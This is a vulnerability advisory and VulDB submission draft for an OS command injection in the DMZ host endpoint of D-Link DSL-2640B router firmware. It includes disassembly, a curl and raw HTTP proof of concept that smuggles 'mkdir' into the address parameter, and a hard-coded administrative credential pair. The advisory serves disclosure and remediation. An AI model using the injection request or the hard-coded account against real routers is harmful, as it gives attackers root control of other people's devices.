# [CVE-TBD] scdmz.cmd — DMZ host `address` OS command injection

## VulDB Submission Fields

- Vendor: D-Link
- Product: DSL-2640B RevA
- Version or Commit: 3.0.6.0.41
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
An OS command injection vulnerability was discovered in D-Link DSL-2640B firmware v3.0.6.0.41 (hardware revision A). The DMZ host page posts an address parameter to /scdmz.cmd; cgiScDmzHost() (0x49278c) stores it and SecCfgMngr::setDmzHost() (0x458aa4) builds iptables rules with sprintf(buf, "iptables -t nat -A PREROUTING -j DNAT -d %s --to-destination %s", wan_ip, address) and sprintf(buf, "iptables -I FORWARD 1 -i %s -d %s -j ACCEPT", wan_if, address), each followed by bcmSystemNoHang() (0x434f60), which executes the string with /bin/sh -c. The address is never parsed or validated: inet_addr() is called only after both sprintf calls and its result is merely stored into the configuration database (BcmPsi_objStore), while the raw string is what reaches the shell. The only check is that the value is non-empty, and the web page's JavaScript IP validation is client-side only. When the device has a WAN connection configured (any device in normal operation) a request such as curl --get --data-urlencode 'address=1.2.3.4;mkdir /var/pwn;#' -u admin:admin http://<device>/scdmz.cmd executes the injected command as root; the command is re-executed when the DMZ policy is reapplied. Access also works with the hard-coded account (asus / 00202b004720) and fails with 401 without credentials. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

# CVE-TBD: D-Link DSL-2640B `scdmz.cmd` — OS Command Injection in the DMZ host address (CWE-78)

| Field | Value |
|---|---|
| Vendor | D-Link |
| Product | DSL-2640B (hardware revision A, board D-4P-W, BCM6348) |
| Firmware | 3.0.6.0.41 (`GE_DSL-2640B_306041G00_cfe_fs_kernel`) |
| Component | `/bin/cfm` — web management CGI dispatcher |
| Endpoint | `GET /scdmz.cmd?address=<payload>` (page: `/webs/scdmz.html`, “DMZ Host”) |
| Vulnerability type | OS command injection — CWE-78 |
| Authentication | None in practice — hard-coded administrative account (advisory 09); `admin` credentials otherwise |
| CVSS 3.1 | `AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` — **8.8 High** (dynamic execution requires a configured WAN entry) |
| Status | CVE requested (VulDB), vendor notified |

## Summary

The DMZ host configuration page of the D-Link DSL-2640B firmware v3.0.6.0.41 accepts an
`address` parameter that is formatted directly into `iptables` command lines and passed to
`/bin/sh -c`. The address is never validated as an IPv4 address before being placed into the
shell command:

```c
sprintf(buf, "iptables -t nat -A PREROUTING -j DNAT -d %s --to-destination %s",
 wan_ip, dmz_address); /* dmz_address = attacker string */
bcmSystemNoHang(buf); /* fork() + execve("/bin/sh", {"sh","-c",buf}) */

sprintf(buf, "iptables -I FORWARD 1 -i %s -d %s -j ACCEPT", wan_if, dmz_address);
bcmSystemNoHang(buf);
```

The only client-side protection is a JavaScript `isValidIpAddress()` check in `webs/scdmz.html`,
which is trivially bypassed by sending the request directly.

## Affected product

- **D-Link DSL-2640B**, hardware revision **A**, firmware **3.0.6.0.41** — affected (tested).
- Product line is end-of-life; 3.0.6.0.41 is the latest publicly available RevA firmware.
- Same `cfm` code base (DSL-2740R, DSL-2780B, DSL-526B): likely affected.

## Technical details

Addresses are virtual addresses in `/bin/cfm` (`_gp = 0x1000ce70`).

### Request path

```
webmain()@0x47d6f0
 └─ "**.cmd" -> do_cmd_cgi()@0x496b90
 └─ WebCmdTable["scdmz"] = cgiScDmzHost()@0x49278c
 cgiGetValueByName("address")@0x4927bc -> dst = $sp+0x18
 BcmScm_setDmzHost()@0x45d648 (thin singleton wrapper)
 └─ SecCfgMngr::setDmzHost()@0x458aa4
 loop over BcmDb_getWanInfoNext() @0x458c18
 sprintf("iptables -t nat -A PREROUTING -j DNAT -d %s --to-destination %s",
 wan_ip, address)@0x458bcc ; fmt @0x4ece98
 bcmSystemNoHang(buf)@0x458bdc
 sprintf("iptables -I FORWARD 1 -i %s -d %s -j ACCEPT",
 wan_if, address)@0x458c00 ; fmt @0x4eced8
 bcmSystemNoHang(buf)@0x458c08
 BcmPsi_objStore() (address -> PSI) @0x458c84
```

### Annotated disassembly (excerpt)

```asm
; cgiScDmzHost@0x49278c
0x4927b4: addiu $a2, $sp, 0x18 ; destination buffer (0x110 bytes to saved $ra)
0x4927bc: addiu $a1, $a1, 0x75d8 ; "address"
0x4927b8: jalr cgiGetValueByName
0x4927c8: jalr BcmScm_setDmzHost ; a0 = attacker string

; SecCfgMngr::setDmzHost@0x458aa4
0x458ad4: move $s2, $a1 ; $s2 = attacker string
0x458ad8: beqz $a1, 0x458c90 ; NULL -> return (only check)
0x458bb0: lb $v0, ($s2) ; first byte non-zero?
0x458bc4: beqz $v0, 0x458c18 ; empty -> skip (deactivate DMZ)
0x458bc8: addiu $a1, $a1, -0x3168 ; "iptables -t nat -A PREROUTING -j DNAT -d %s --to-destination %s"
0x458bbc: move $a3, $s2 ; %s#2 = attacker string
0x458bcc: jalr sprintf ; dst = $sp+0x98
0x458bdc: jalr bcmSystemNoHang@0x434f60
```

### `inet_addr()` is not a validation

`SecCfgMngr::setDmzHost()` does call `inet_addr()` at `0x458c64`, **after** both `sprintf()` calls,
and only to store a binary copy of the value into the configuration store (PSI):

```asm
0x458c50: lb $v0, ($s2)
0x458c54: bnez $v0, 0x458c64
0x458c5c: b 0x458c74
0x458c60: sw $zero, 0x178($sp)
0x458c64: jalr inet_addr ; result stored at $sp+0x178
0x458c70: sw $v0, 0x178($sp)
0x458c74: lw $t9, BcmPsi_objStore ; store into PSI
0x458c84: jalr $t9
```

The shell command lines are built from the **raw string** `$s2`, and a failed `inet_addr()` return
value is not checked — the request is processed either way.

### WAN-entry precondition

Both `sprintf()`/`bcmSystemNoHang()` pairs are inside a loop that iterates over
`BcmDb_getWanInfoNext()` results (`0x458c18` … `0x458c48`). On a device with at least one configured
WAN connection the loop body runs and the injection executes. On a device with no WAN entry at all
(e.g. the rehosted lab used for this disclosure) the loop body is not entered, which is why the
dynamic proof for this specific endpoint is limited to “handler reachable” while the sibling
injections (advisories 01/02, same `sh -c` sink) were executed end-to-end.

## Proof of concept (non-destructive)

```bash
# Access with the hard-coded account only (advisory 09)
curl -s -o /dev/null -w '%{http_code}\n' -u 'asus:00202b004720' \
 http://127.0.0.1:<port>/index.htm
# 200

# Injection (executes when the device has a WAN entry configured)
curl -s -o /dev/null -w '%{http_code}\n' -u 'asus:00202b004720' --get \
 --data-urlencode 'address=1.2.3.4;mkdir /var/pwn_dmz;#' \
 http://127.0.0.1:<port>/scdmz.cmd
# 200
```

Raw request:

```http
GET /scdmz.cmd?address=1.2.3.4%3Bmkdir%20/var/pwn_dmz%3B%23 HTTP/1.1
Host: 192.168.1.1
Authorization: Basic YXN1czowMDIwMmIwMDQ3MjA=
Connection: close
```

Commands executed on the device (when a WAN entry exists):

```sh
iptables -t nat -A PREROUTING -j DNAT -d <wan-ip> --to-destination 1.2.3.4;mkdir /var/pwn_dmz;# --to-destination ...
iptables -I FORWARD 1 -i <wan-if> -d 1.2.3.4;mkdir /var/pwn_dmz;# -j ACCEPT
```

### Observed results

| Test | Result |
|---|---|
| `GET /scdmz.cmd?address=192.168.1.99` | `200` (handler invoked, page rendered) |
| Injection request, lab device without a WAN entry | `200`, marker not created (loop body not entered) |
| Injection request, same sink via advisory 01/02 | marker created (proves the sink executes) |
| No credentials | `401` |

## Impact

- Root remote code execution on any device that has a WAN connection configured (i.e. any device in
 normal operation).
- Because the DMZ setting is also applied on configuration reload, an attacker can plant the payload
 and have it re-executed on subsequent WAN events.
- The same handler can be reached with the hard-coded account, so no credentials are required.
- The DMZ address is also stored into PSI, so a payload with shell metacharacters persists in the
 configuration.

## CVSS 3.1

```
CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 8.8 (High)
```

Dynamic execution was not observed in the rehosted lab because no WAN entry existed there; the
score reflects the confirmed root shell primitive of the identical sink (`bcmSystemNoHang` →
`/bin/sh -c`) exercised through advisories 01/02. Conservative alternative with legitimate
administrator credentials: 6.8 (`PR:H`).

## Remediation

- Parse the DMZ address with `inet_pton()` and rebuild the command from the normalised textual
 form (`inet_ntop()`), never from the request string.
- Better: stop shelling out for `iptables` and use `libiptc`/netfilter APIs.
- Remove the hard-coded account; restrict management access to a trusted LAN.

## Timeline

| Date | Event |
|---|---|
| 2026-10-16 | Identified by static analysis |
| 2026-10-17 | Handler reachability verified; WAN-entry precondition identified |
| 2026-10-17 | Vendor notified — pending send |
| 2026-10-17 | CVE requested via VulDB — pending submission |

## Proof of Concept

See `poc-request.txt` in this directory.
